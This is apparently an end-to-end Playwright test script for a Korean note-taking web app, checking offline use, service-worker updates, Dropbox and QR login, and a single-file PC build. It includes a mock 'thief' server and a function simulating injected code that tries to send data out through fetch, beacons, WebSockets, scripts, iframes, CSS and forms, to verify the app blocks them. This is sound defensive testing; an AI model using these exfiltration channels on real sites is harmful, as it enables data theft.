// 내보낸 모양 그대로의 시험: 오프라인, 새 버전으로 바뀌기, 파일 하나짜리 PC판
// node test/e2e-ship.mjs [스크린샷 폴더]   (npm run build 와 build:single 을 먼저 한다)
import { cpSync, existsSync, mkdtempSync, readdirSync, readFileSync, renameSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:http';
import { createRequire } from 'node:module';
import { tmpdir } from 'node:os';
import { extname, join, resolve } from 'node:path';
import { PDFDocument, StandardFonts } from 'pdf-lib';
import { setting } from './e2e-lib.mjs';
const { chromium } = createRequire(import.meta.url)('playwright');
const out = process.argv[2] ?? 'test-shots';

let failed = 0;
const ok = (what, cond, extra = '') => {
  if (!cond) failed++;
  console.log(`${cond ? 'ok  ' : 'FAIL'} ${what}${cond ? '' : ` ${extra}`}`);
};
const d = await PDFDocument.create();
d.addPage([595, 842]).drawText('offline drawing', { x: 60, y: 700, size: 24, font: await d.embedFont(StandardFonts.Helvetica) });
const pdf = Buffer.from(await d.save());
const dxf = readFileSync(new URL('./fixtures/plan.dxf', import.meta.url));

/** 첫 메모를 만들어 파일을 붙이고 열어 본다. 그려진 점의 수를 돌려준다. */
async function openFile(page, title, name, mimeType, buffer) {
  await page.getByRole('button', { name: '새 메모' }).first().click();
  await page.locator('.ProseMirror-focused').waitFor();
  await page.getByLabel('제목', { exact: true }).fill(title);
  const [fc] = await Promise.all([page.waitForEvent('filechooser'), page.getByRole('button', { name: /파일 첨부/ }).click()]);
  await fc.setFiles({ name, mimeType, buffer });
  await page.locator('.sheet-open img').waitFor({ timeout: 20000 });
  await page.locator('.sheet-open').click();
  await page.locator('.sheet').getByRole('button', { name: '펜', exact: true }).waitFor();
  await page.waitForTimeout(900);
  const n = await page.evaluate(() => {
    const c = document.querySelector('.board-layer');
    const p = c.getContext('2d').getImageData(0, 0, c.width, c.height).data;
    let k = 0;
    for (let i = 0; i < p.length; i += 4) if (p[i + 3] && p[i] < 150 && p[i + 1] < 150) k++;
    return k;
  });
  await page.getByRole('button', { name: '필기 닫기' }).click();
  await page.locator('.editor-top').getByRole('button', { name: '닫기' }).click();
  return n;
}

/** 화면에 나쁜 코드가 끼어들었다고 치고, 여러 방법으로 다른 서버에 데이터를 보내 본다. 도착한 수를 돌려준다. */
let stolen = [];
const thief = createServer((q, r) => {
  if (q.url === '/blank') return r.writeHead(200, { 'content-type': 'text/html' }).end('<!doctype html><body>');
  stolen.push(q.url);
  r.writeHead(200, { 'access-control-allow-origin': '*' }).end('window.hacked = true');
}).listen(8805);
async function leaks(page) {
  stolen = [];
  const ran = await page.evaluate(async () => {
    const to = (w) => `http://localhost:8805/${w}`;
    await fetch(to('fetch')).catch(() => {});
    navigator.sendBeacon(to('beacon'), 'x');
    try { new WebSocket('ws://localhost:8805/ws'); } catch { /* 막히면 예외가 난다 */ }
    const add = (tag, set) => { const e = document.createElement(tag); set(e); document.body.append(e); return e; };
    const all = [
      add('img', (e) => { e.src = to('img'); }),
      add('script', (e) => { e.src = to('script'); }),
      add('script', (e) => { e.textContent = 'window.hacked = true'; }),
      add('iframe', (e) => { e.src = to('iframe'); }),
      add('div', (e) => { e.style.backgroundImage = `url(${to('css')})`; e.style.height = '9px'; }),
      add('form', (e) => { e.action = to('form'); e.target = 'x'; e.method = 'post'; })
    ];
    all[5].submit();
    await new Promise((r) => setTimeout(r, 800));
    all.forEach((e) => e.remove());
    return !!window.hacked;
  });
  return [...stolen, ...(ran ? ['코드 실행'] : [])];
}

// 1. 웹판: 하위 주소(…github.io/Journal/)에 올린 것과 같게 한다
const v1 = mkdtempSync(join(tmpdir(), 'journal-'));
const v2 = mkdtempSync(join(tmpdir(), 'journal-'));
cpSync('dist', v1, { recursive: true });
cpSync('dist', v2, { recursive: true });
const js = readdirSync(join(v2, 'assets')).find((f) => /^index-.*\.js$/.test(f));
const js2 = js.replace(/-.*/, '-NEWBUILD.js');
const old = readFileSync(join(v2, 'assets', js), 'utf8');
const next = old.replace(/(개에서 찾기.:.)Search/, '$1새 버전 찾기');
if (next === old) throw new Error('새 버전을 흉내 낼 글자를 찾지 못했습니다');
writeFileSync(join(v2, 'assets', js), next);
renameSync(join(v2, 'assets', js), join(v2, 'assets', js2));
for (const f of ['index.html', 'sw.js']) writeFileSync(join(v2, f), readFileSync(join(v2, f), 'utf8').replaceAll(js, js2).replace(/journal-[0-9a-f]{10}/, 'journal-next'));

let root = v1;
const type = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.png': 'image/png', '.svg': 'image/svg+xml', '.webmanifest': 'application/manifest+json' };
const srv = createServer((q, r) => {
  const p = new URL(q.url, 'http://x').pathname.replace(/^\/(Journal|rememo)\//, '') || 'index.html';
  try {
    const b = readFileSync(join(root, p));
    r.writeHead(200, { 'content-type': type[extname(p)] ?? 'application/octet-stream' }).end(b);
  } catch {
    r.writeHead(404).end();
  }
}).listen(8807);
const browser = await chromium.launch({ env: { ...process.env, LANG: 'C.UTF-8', LC_ALL: 'C.UTF-8' } });
try {
  const ctx = await browser.newContext({ locale: 'ko-KR', viewport: { width: 1280, height: 820 } });
  ctx.setDefaultTimeout(6000);
  await ctx.addInitScript(() => { try { localStorage.setItem('journal-solo', '1'); } catch { /* 빈 화면 */ } });
  const page = await ctx.newPage();
  const errors = [];
  page.on('pageerror', (e) => errors.push(e.message));
  // 옛 주소에서 쓰던 브라우저: 옛 화면이 보관되어 있고 메모가 하나 있다
  await page.goto('http://localhost:8807/rememo/');
  await page.evaluate(() => navigator.serviceWorker.ready);
  await page.getByRole('button', { name: '새 메모' }).first().click();
  await page.locator('.ProseMirror-focused').waitFor();
  await page.getByLabel('제목', { exact: true }).fill('옛 주소에서 쓴 메모');
  await page.waitForTimeout(500);
  await page.goto('http://localhost:8807/Journal/');
  await page.getByText('옛 주소에서 쓴 메모').first().waitFor();
  await page.waitForTimeout(500);
  const scopes = await page.evaluate(async () => (await navigator.serviceWorker.getRegistrations()).map((r) => new URL(r.scope).pathname));
  ok('주소가 바뀌어도 메모가 이어지고 옛 화면은 치운다', scopes.join() === '/Journal/', scopes.join());
  await page.evaluate(() => navigator.serviceWorker.ready);
  await page.waitForTimeout(500);
  const blank = await ctx.newPage();
  await blank.goto('http://localhost:8805/blank');
  const open = await leaks(blank);
  ok('(견줄 것) 막지 않은 화면에서는 모두 새어 나간다', open.length >= 8, open.join());
  await blank.close();
  const web = await leaks(page);
  ok('웹판은 드롭박스 말고 다른 곳으로 데이터를 보낼 수 없다', !web.length, web.join());
  let went;
  await ctx.route('https://www.dropbox.com/**', (r) => {
    went = Object.fromEntries(new URL(r.request().url()).searchParams);
    return r.fulfill({ contentType: 'text/html; charset=utf-8', body: '로그인 화면' });
  });
  // 처음 여는 기기
  const other = await ctx.browser().newContext();
  const asked = [];
  let shut = false;
  await other.route('https://firestore.googleapis.com/**', (r) => {
    asked.push(r.request().url());
    return shut ? r.abort() : r.fulfill({ status: 404, contentType: 'application/json', headers: { 'access-control-allow-origin': '*' }, body: '{"error":{"code":404,"message":"Document not found."}}' });
  });
  const fresh = await other.newPage();
  await fresh.goto('http://localhost:8807/Journal/');
  await fresh.locator('svg.qr').waitFor({ timeout: 10000 }).catch(() => {});
  ok('전달함이 들어 있어 코드를 적지 않고 QR로 로그인한다', await fresh.locator('svg.qr').count() === 1 && await fresh.getByLabel('코드', { exact: true }).count() === 0 && asked.length > 0 && asked.every((u) => /\/v1\/projects\/[a-z0-9-]+\/databases\/\(default\)\/documents\/box\/[0-9a-f]{32}$/.test(u)), asked.join());
  shut = true;
  await fresh.reload();
  await fresh.getByLabel('코드', { exact: true }).waitFor({ timeout: 10000 }).catch(() => {});
  await fresh.locator('svg.qr').waitFor({ timeout: 10000 }).catch(() => {});
  ok('전달함이 막힌 곳에서도 QR이 먼저 나오고, 비밀번호를 넣는 로그인은 접혀 있다', await fresh.locator('svg.qr').count() === 1 && await fresh.getByLabel('코드', { exact: true }).isVisible() && !await fresh.getByRole('button', { name: 'Dropbox로 로그인' }).isVisible() && await fresh.getByLabel('암호화 폴더 App key').count() === 0, (await fresh.locator('body').innerText()).slice(0, 200));
  await other.close();
  await page.getByRole('button', { name: 'Dropbox로 로그인' }).first().click();
  await page.getByText('로그인 화면').waitFor();
  ok('웹판은 단추 하나로 드롭박스 로그인 화면에 간다', /^[a-z0-9]{15}$/.test(went.client_id) && went.redirect_uri === 'http://localhost:8807/Journal/' && went.code_challenge_method === 'S256', JSON.stringify(went));
  await page.goto('http://localhost:8807/Journal/');
  await page.getByRole('button', { name: '새 메모' }).first().waitFor();
  await ctx.setOffline(true);
  srv.closeAllConnections();
  await page.reload();
  ok('인터넷이 없어도 열린다', await page.getByRole('button', { name: '새 메모' }).first().isVisible());
  ok('인터넷이 없어도 PDF를 연다', await openFile(page, '오프라인', 'a.pdf', 'application/pdf', pdf) > 100);
  ok('인터넷이 없어도 도면을 연다', await openFile(page, '도면', 'b.dxf', '', dxf) > 100);
  await ctx.setOffline(false);

  root = v2;
  await page.reload();
  await page.waitForTimeout(1200);
  const seen = await page.getByPlaceholder('새 버전 찾기').count();
  // 새 서비스 워커는 화면이 뜬 뒤 브라우저가 알아서 설치한다
  let keys = [];
  for (let i = 0; i < 20 && keys.join() !== 'journal-next'; i++) {
    await page.waitForTimeout(500);
    keys = await page.evaluate(() => caches.keys());
  }
  ok('새 버전을 올리면 다시 열 때 바뀐다', seen === 1);
  ok('옛 버전이 보관한 파일은 치운다', keys.join() === 'journal-next', keys.join());
  ok('메모는 그대로 있다', await page.locator('article').count() === 3);
  await ctx.setOffline(true);
  await page.reload();
  ok('새 버전도 인터넷 없이 열린다', await page.getByPlaceholder('새 버전 찾기').count() === 1);
  ok('웹판 화면 오류 없음', !errors.length, errors.join(' | '));
  await ctx.close();

  const assets = readdirSync('dist/assets');
  const kept = JSON.parse(/const FILES = (\[.*?\]);/.exec(readFileSync('dist/sw.js', 'utf8'))[1]);
  const lost = kept.filter((x) => !existsSync(join('dist', x)));
  ok('오프라인 보관 목록의 파일이 모두 있다', kept.length > 5 && !lost.length, lost.join());
  // 오류 메모에 원본의 자리가 맞게 적히는지. 빌드 도구가 코드를 옮기면 어긋날 수 있다
  const wrong = readdirSync('dist/places').flatMap((f) => {
    const code = readFileSync(join('dist/assets', f.slice(0, -5)), 'utf8').split('\n');
    return code.length === JSON.parse(readFileSync(join('dist/places', f), 'utf8')).lines.length ? [] : [f];
  });
  ok('원본의 자리를 찾는 표가 코드와 줄이 맞는다', !wrong.length, wrong.join());
  ok('안드로이드가 풀어서 이름을 바꾸는 .gz가 없다', !assets.some((x) => x.endsWith('.gz')) && assets.filter((x) => x.endsWith('.ttfz')).length === 2, assets.filter((x) => /gz|ttf/.test(x)).join());

  // 2. 파일 하나짜리 PC판
  const one = await browser.newContext({ locale: 'ko-KR', viewport: { width: 1280, height: 820 }, offline: true });
  one.setDefaultTimeout(6000);
  await one.addInitScript(() => { try { localStorage.setItem('journal-solo', '1'); } catch { /* 빈 화면 */ } });
  const f = await one.newPage();
  const bad = [];
  f.on('pageerror', (e) => bad.push(e.message));
  await f.goto(`file://${resolve('dist-single/index.html')}`);
  // 압축한 글꼴은 H4sI로 시작한다. 파일 하나 안에 들어 있고 읽을 수도 있어야 메모를 PDF로 만든다
  const fonts = [...new Set(readFileSync('dist-single/index.html', 'utf8').match(/data:[\w/.-]+;base64,H4sI[A-Za-z0-9+/=]{100000,}/g) ?? [])];
  const read = await f.evaluate((l) => Promise.all(l.map(async (u) => (await (await fetch(u)).arrayBuffer()).byteLength)), fonts).catch((e) => [e.message]);
  ok('PDF에 쓰는 글꼴이 파일 하나 안에 들어 있다', read.filter((n) => n > 300000).length >= 2, read.join());
  await f.getByRole('button', { name: 'Setting' }).click();
  ok('PC판은 앱 키를 적지 않고 코드를 받는다', await f.getByLabel('App key').count() === 0 && await f.getByRole('button', { name: '코드 받기' }).isEnabled() && await f.getByRole('button', { name: 'Dropbox로 로그인' }).count() === 0);
  await f.getByRole('dialog', { name: 'Setting' }).getByRole('button', { name: '닫기' }).click();
  ok('PC판에서 PDF를 연다', await openFile(f, 'PDF', 'a.pdf', 'application/pdf', pdf) > 100);
  ok('PC판에서 도면을 연다', await openFile(f, '도면', 'b.dxf', '', dxf) > 100);
  if (process.env.DWG) ok('PC판에서 DWG를 연다', await openFile(f, 'DWG', 'c.dwg', '', readFileSync(process.env.DWG)) > 100);
  // 읽지 못하는 파일이라도 읽기 프로그램 자체는 막히지 않고 돌아야 한다
  const warned = [];
  f.on('console', (m) => warned.push(m.text()));
  await f.getByRole('button', { name: '새 메모' }).first().click();
  const [fc] = await Promise.all([f.waitForEvent('filechooser'), f.getByRole('button', { name: /파일 첨부/ }).click()]);
  await fc.setFiles({ name: '깨짐.dwg', mimeType: '', buffer: Buffer.from('AC1032 broken') });
  await f.getByText('미리보기를 만들지 못했습니다').waitFor();
  await f.locator('.editor-top').getByRole('button', { name: '닫기' }).click();
  ok('PC판에서 DWG 읽기 프로그램이 돈다', warned.some((w) => w.includes('도면을 읽지 못했습니다')) && !warned.some((w) => w.includes('Content Security Policy')), warned.join(' | '));
  await f.screenshot({ path: `${out}/60-single.png` });
  // 저장할 자리를 묻는 창은 시험에서 누를 수 없으므로 내려받는 방식으로 본다
  await f.evaluate(() => { delete window.showSaveFilePicker; window.showSaveFilePicker = undefined; });
  await setting(f, '백업과 가져오기');
  await f.getByRole('button', { name: '백업 만들기' }).click();
  await f.getByLabel('백업 암호', { exact: true }).fill('long-enough-1');
  await f.getByLabel('백업 암호 한 번 더', { exact: true }).fill('long-enough-1');
  await f.getByText('암호를 따로 적어 두었습니다').click();
  const [zip] = await Promise.all([f.waitForEvent('download', { timeout: 15000 }), f.getByRole('button', { name: '저장할 곳 고르기' }).click()]);
  const made = readFileSync(await zip.path());
  ok('PC판에서 백업을 만든다', made.subarray(0, 2).toString() === 'PK' && made.length > 1000 && !made.includes('PDF.json'), String(made.length));
  await f.getByRole('dialog', { name: 'Setting' }).getByRole('button', { name: '닫기' }).first().click();
  await one.setOffline(false);
  const pcLeaks = await leaks(f);
  ok('PC판도 드롭박스 말고 다른 곳으로 데이터를 보낼 수 없다', !pcLeaks.length, pcLeaks.join());
  ok('PC판 화면 오류 없음', !bad.length, bad.join(' | '));
} catch (e) {
  ok('끝까지 진행', false, e.message.split('\n').slice(0, 5).join(' | '));
}
await browser.close();
srv.close();
thief.close();
console.log(failed ? `\n실패 ${failed}건` : '\n모두 통과');
process.exit(failed ? 1 : 0);
